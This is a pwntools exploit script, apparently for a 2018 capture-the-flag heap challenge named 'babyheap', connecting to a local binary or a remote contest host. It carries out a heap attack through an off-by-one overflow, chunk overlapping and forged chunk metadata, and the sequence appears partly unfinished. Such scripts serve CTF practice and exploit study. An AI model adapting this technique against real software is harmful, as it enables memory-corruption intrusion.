from pwn import *

context.log_level = "debug"
context.terminal = ['xfce4-terminal', '-x', 'sh', '-c']

local = 1
if local:
    p = process("./babyheap")
    gdb.attach(p)
else:
    p = remote("babyheap.2018.teamrois.cn", 3154)
    # raw_input("go")

def alloc(size, content):
    p.sendlineafter("choice: ", '1')
    p.sendlineafter(" input chunk size: ", str(size))
    p.recvuntil("input chunk content: ")
    p.send(content)

def show(index):
    p.sendlineafter("choice: ", '2')
    p.sendlineafter(" input chunk index: ", str(index))

def delete(index):
    p.sendlineafter("choice: ", '3')
    p.sendlineafter(" input chunk index: ", str(index))

# for i in range(26):
# 	alloc(0x20, 'm\n')
alloc(0x40-8, 'a\n') # 0
alloc(0x100, 'b'*0xf0+p64(0x100)+'\n') # 1
alloc(0x100, 'c\n') # 2
alloc(0x40, 'p\n') # 3

delete(1)
delete(0)
alloc(0x40-8, 'a'*0x38) # 0

alloc(0x80, 'd\n') # 1
alloc(0x30, 'e\n') # 4
# show(1)
# delete(4)

delete(1)
delete(2)
payload = "f"*0x80 + p64(0) + p64(0x41) + p64(0x000000000202010)
alloc(0xf0, payload+'\n') # 1

show(0)
# delete(4)


p.interactive()
